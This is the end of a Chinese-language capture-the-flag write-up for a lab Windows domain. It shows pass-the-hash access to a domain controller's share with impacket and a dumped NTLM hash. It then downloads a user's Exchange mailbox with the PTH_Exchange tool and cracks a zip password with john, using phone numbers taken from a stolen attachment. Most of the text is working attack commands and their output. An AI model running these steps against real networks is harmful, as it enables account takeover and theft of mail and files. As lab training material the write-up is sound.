2022/10/23  14:34    <DIR>          Contacts
2022/10/23  14:34    <DIR>          Desktop
2022/10/23  14:34    <DIR>          Documents
2022/10/23  14:34    <DIR>          Downloads
2022/10/23  14:34    <DIR>          Favorites
2022/10/23  21:34    <DIR>          flag
2022/10/23  14:34    <DIR>          Links
2022/10/23  14:34    <DIR>          Music
2022/10/23  14:34    <DIR>          Pictures
2022/10/23  14:34    <DIR>          Saved Games
2022/10/23  14:34    <DIR>          Searches
2022/10/23  14:34    <DIR>          Videos
               0 个文件              0 字节
              14 个目录 28,635,594,752 可用字节

C:\Users\Administrator> type flag\f*

flag\flag.txt

____  ___.___   _____   ________ __________    _____    _______    ________
\   \/  /|   | /  _  \  \_____  \\______   \  /  _  \   \      \  /  _____/
 \     / |   |/  /_\  \  /   |   \|       _/ /  /_\  \  /   |   \/   \  ___
 /     \ |   /    |    \/    |    \    |   \/    |    \/    |    \    \_\  \
/___/\  \|___\____|__  /\_______  /____|_  /\____|__  /\____|__  /\______  /
      \_/            \/         \/       \/         \/         \/        \/

flag04: flag{411ce50b-da03-44e8-95a3-7058a3c711ca}
```

# PTH Exchange

最后来看 DC 机器

```cmd
└─# proxychains -q impacket-smbclient -hashes :7acbc09a6c0efd81bfa7d5a1d4238beb xiaorang.lab/administrator@172.22.3.26 -dc-ip 172.22.3.2
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

Type help for list of commands
# use C$
# cd /Users/Lumia/Desktop
# ls
drw-rw-rw-          0  Sun Oct 23 21:40:24 2022 .
drw-rw-rw-          0  Sun Oct 23 20:22:44 2022 ..
-rw-rw-rw-        282  Sun Oct 23 20:22:55 2022 desktop.ini
-rw-rw-rw-     668436  Sun Oct 23 21:40:16 2022 secret.zip
# get secret.zip
```

flag 就在压缩包中，但需要密码

![](https://img.dkdun.cn/v1/2025/12/3727af254e56e0d2.png)

之前是拿到了 Lumia 的 hash

```cmd
xiaorang.lab\Lumia:1146:aad3b435b51404eeaad3b435b51404ee:862976f8b23c13529c2fb1428e710296:::
```

[Jumbo-WJB/PTH_Exchange: If you only have hash, you can still operate exchange](https://github.com/Jumbo-WJB/PTH_Exchange) 获取邮件

```cmd
python pthexchange.py  --target https://mail.exchange.com --username "yourusername" --password "yourpassword" --action Download
```

然后下载邮件

```cmd
└─# proxychains -q python pthexchange.py  --target https://172.22.3.9/ --username "Lumia" --password "862976f8b23c13529c2fb1428e710296:862976f8b23c13529c2fb1428e710296" --action Download
2025-09-07 17:38:13,461 - DEBUG - [Stage 777] Get Mails Stage 1 Finditem ing...
/usr/lib/python3/dist-packages/ntlm_auth/rc4.py:18: CryptographyDeprecationWarning: ARC4 has been moved to cryptography.hazmat.decrepit.ciphers.algorithms.ARC4 and will be removed from this module in 48.0.0.
  algo = algorithms.ARC4(key)
2025-09-07 17:38:14,936 - DEBUG - [Stage 777] Get Mails Stage 2 GetItem ing...
2025-09-07 17:38:18,530 - DEBUG - [Stage 777] Get Mails Stage 3 Downloaditem ing...
[+] Item [output/item-0.eml] saved successfully
2025-09-07 17:38:18,539 - DEBUG - [Stage 555] Ready Download Attachmenting...
2025-09-07 17:38:18,794 - DEBUG - [Stage 555] Determine if there are attachments in the email...
2025-09-07 17:38:18,794 - DEBUG - [Stage 555] This Mail Has Attachment...
2025-09-07 17:38:18,794 - DEBUG - [Stage 555] Start Get Attachment Content...
2025-09-07 17:38:21,245 - DEBUG - [Stage 555] Start Download Attachment...
[+] Item [output/item-0-secret.zip] saved successfully
2025-09-07 17:38:21,249 - DEBUG - [Stage 777] Get Mails Stage 2 GetItem ing...
2025-09-07 17:38:21,448 - DEBUG - [Stage 777] Get Mails Stage 3 Downloaditem ing...
[+] Item [output/item-1.eml] saved successfully
2025-09-07 17:38:21,449 - DEBUG - [Stage 555] Ready Download Attachmenting...
2025-09-07 17:38:21,635 - DEBUG - [Stage 555] Determine if there are attachments in the email...
2025-09-07 17:38:21,635 - DEBUG - [Stage 555] This Mail Has Attachment...
2025-09-07 17:38:21,635 - DEBUG - [Stage 555] Start Get Attachment Content...
2025-09-07 17:38:21,847 - DEBUG - [Stage 555] Start Download Attachment...
[+] Item [output/item-1-phone lists.csv] saved successfully
```

拿到一些文件，其中有一封邮件

![](https://img.dkdun.cn/v1/2025/12/14369fd9205e3afc.png)

“Encrypt with your phone number.”，提示手机号解密，提取手机号对 zip 爆破

```cmd
└─# cut -d ',' -f3 item-1-phone\ lists.csv > phone.txt

┌──(root㉿butt3rf1y)-[/home/butt3rf1y/PTH_Exchange-main/output]
└─# zip2john item-0-secret.zip >hash
ver 2.0 item-0-secret.zip/flag.docx PKZIP Encr: cmplen=668284, decmplen=671056, crc=AFEF0968 ts=AB91 cs=afef type=8

┌──(root㉿butt3rf1y)-[/home/butt3rf1y/PTH_Exchange-main/output]
└─# john --wordlist=phone.txt hash
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 16 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
18763918468      (item-0-secret.zip/flag.docx)
1g 0:00:00:00 DONE (2025-09-07 17:45) 16.66g/s 8350p/s 8350c/s 8350C/s phone..15989600577
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

密码 18763918468

![](./images/04.webp)

```apache
flag03: flag{cf0c753c-233f-4729-8984-0746ea5878b7}
```
